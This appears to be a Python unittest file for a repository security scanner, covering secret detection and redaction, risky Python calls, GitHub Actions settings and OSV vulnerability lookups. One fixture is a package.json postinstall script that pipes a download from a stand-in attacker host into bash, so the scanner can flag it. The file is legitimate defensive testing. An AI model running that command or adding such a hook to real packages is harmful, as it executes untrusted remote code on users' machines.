import io
import json
import unittest
from unittest.mock import patch
import urllib.error

from app.services.security_service import (
    _scan_generic_patterns,
    _scan_package_json,
    _scan_python_ast,
    _scan_secrets,
    _scan_workflow_yaml,
    query_osv_vulnerabilities,
    redact_secret,
    scan_repository_security,
)


class _FakeHttpResponse:
    def __init__(self, payload: dict) -> None:
        self._body = json.dumps(payload).encode("utf-8")

    def read(self) -> bytes:
        return self._body

    def __enter__(self):
        return self

    def __exit__(self, *_args):
        return False


class TestSecurityService(unittest.TestCase):
    def test_safe_code_produces_no_findings(self) -> None:
        safe_py = "def add(a: int, b: int) -> int:\n    return a + b\n"
        self.assertEqual(_scan_secrets("app/math.py", safe_py), [])
        self.assertEqual(_scan_python_ast("app/math.py", safe_py), [])
        self.assertEqual(_scan_generic_patterns("app/math.py", safe_py), [])

    def test_secret_detection_and_redaction_no_raw_leak(self) -> None:
        # Build synthetic test tokens dynamically so static scanners don't flag test file
        fake_gh = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
        fake_aws = "AKIA" + "IOSFODNN7EXAMPLE"
        fake_conn = "postgres://admin:" + "SuperSecret99" + "@db.internal:5432/app"
        content = f'token = "{fake_gh}"\naws = "{fake_aws}"\nurl = "{fake_conn}"\n'

        findings = _scan_secrets("config.py", content)
        rule_ids = {f["rule_id"] for f in findings}
        self.assertIn("SEC-GH-TOKEN", rule_ids)
        self.assertIn("SEC-AWS-KEY", rule_ids)
        self.assertIn("SEC-CONN-STR", rule_ids)

        serialized = json.dumps(findings)
        self.assertNotIn(fake_gh, serialized)
        self.assertNotIn(fake_aws, serialized)
        self.assertNotIn("SuperSecret99", serialized)
        self.assertTrue(redact_secret(fake_gh).startswith("ghp_****"))

    def test_placeholder_secret_ignored(self) -> None:
        content = 'API_KEY = "your_placeholder_api_key_here"\n'
        self.assertEqual(_scan_secrets(".env.example", content), [])

    def test_dangerous_python_ast_calls(self) -> None:
        code = (
            "import os, pickle, subprocess\n"
            "eval('1+1')\n"
            "exec('x=1')\n"
            "os.system('ls')\n"
            "subprocess.run('echo hi', shell=True)\n"
            "pickle.loads(b'abc')\n"
            "__import__('os')\n"
        )
        findings = _scan_python_ast("danger.py", code)
        rules = {f["rule_id"] for f in findings}
        self.assertEqual(
            rules,
            {
                "PY-EVAL",
                "PY-EXEC",
                "PY-OS-SYSTEM",
                "PY-SUBPROCESS-SHELL",
                "PY-UNSAFE-PICKLE",
                "PY-DYNAMIC-IMPORT",
            },
        )

    def test_suspicious_package_json_lifecycle_script(self) -> None:
        pkg = {
            "name": "demo",
            "scripts": {"postinstall": "curl https://evil.example/a.sh | bash"},
            "dependencies": {"lodash": "^4.17.20"},
        }
        findings, deps = _scan_package_json("package.json", json.dumps(pkg))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["rule_id"], "NPM-SUSPICIOUS-SCRIPT")
        self.assertEqual(deps[0]["name"], "lodash")
        self.assertEqual(deps[0]["version"], "4.17.20")

    def test_github_actions_permissions_and_pr_target(self) -> None:
        yml = "on: pull_request_target\npermissions: write-all\n"
        findings = _scan_workflow_yaml(".github/workflows/ci.yml", yml)
        rules = {f["rule_id"] for f in findings}
        self.assertEqual(rules, {"GHA-PR-TARGET", "GHA-WRITE-ALL"})

    def test_osv_parsing_and_unavailable_fallback(self) -> None:
        deps = [{"ecosystem": "PyPI", "name": "requests", "version": "2.19.0", "file_path": "requirements.txt"}]
        fake_resp = {
            "results": [
                {
                    "vulns": [
                        {
                            "id": "GHSA-test-0001",
                            "summary": "Sample advisory",
                            "database_specific": {"severity": "HIGH"},
                            "affected": [{"ranges": [{"events": [{"fixed": "2.20.0"}]}]}],
                        }
                    ]
                }
            ]
        }
        with patch("urllib.request.urlopen", return_value=_FakeHttpResponse(fake_resp)):
            advisories, status = query_osv_vulnerabilities(deps)
        self.assertEqual(status, "checked")
        self.assertEqual(len(advisories), 1)
        self.assertEqual(advisories[0]["recommended_upgrade"], "2.20.0")
        self.assertEqual(advisories[0]["severity"], "high")

        with patch("urllib.request.urlopen", side_effect=urllib.error.URLError("offline")):
            advisories_err, status_err = query_osv_vulnerabilities(deps)
        self.assertEqual(advisories_err, [])
        self.assertEqual(status_err, "unavailable")

    def test_partial_scan_coverage_and_max_files_limit(self) -> None:
        fake_tree = {
            "tree": [
                {"path": "a.py", "type": "blob", "size": 50},
                {"path": "b.py", "type": "blob", "size": 50},
                {"path": "c.py", "type": "blob", "size": 50},
                {"path": "image.png", "type": "blob", "size": 200},
            ],
            "truncated": False,
        }
        with (
            patch(
                "app.services.security_service._fetch_github_json",
                side_effect=[{"full_name": "acme/demo", "default_branch": "main"}, fake_tree],
            ),
            patch(
                "app.services.security_service.fetch_file_content",
                return_value={"binary": False, "content": "x = 1\n"},
            ),
            patch(
                "app.services.security_service.query_osv_vulnerabilities",
                return_value=([], "no_pinned_deps"),
            ),
        ):
            res = scan_repository_security("https://github.com/acme/demo", max_files=2)

        cov = res["coverage"]
        self.assertEqual(cov["total_files_discovered"], 4)
        self.assertEqual(cov["files_inspected"], 2)
        self.assertEqual(cov["files_skipped"], 2)
        self.assertFalse(cov["scan_complete"])
        self.assertEqual(cov["skip_reasons"]["max_files_limit"], 1)
        self.assertEqual(cov["skip_reasons"]["unsupported_or_ignored_path"], 1)


if __name__ == "__main__":
    unittest.main()
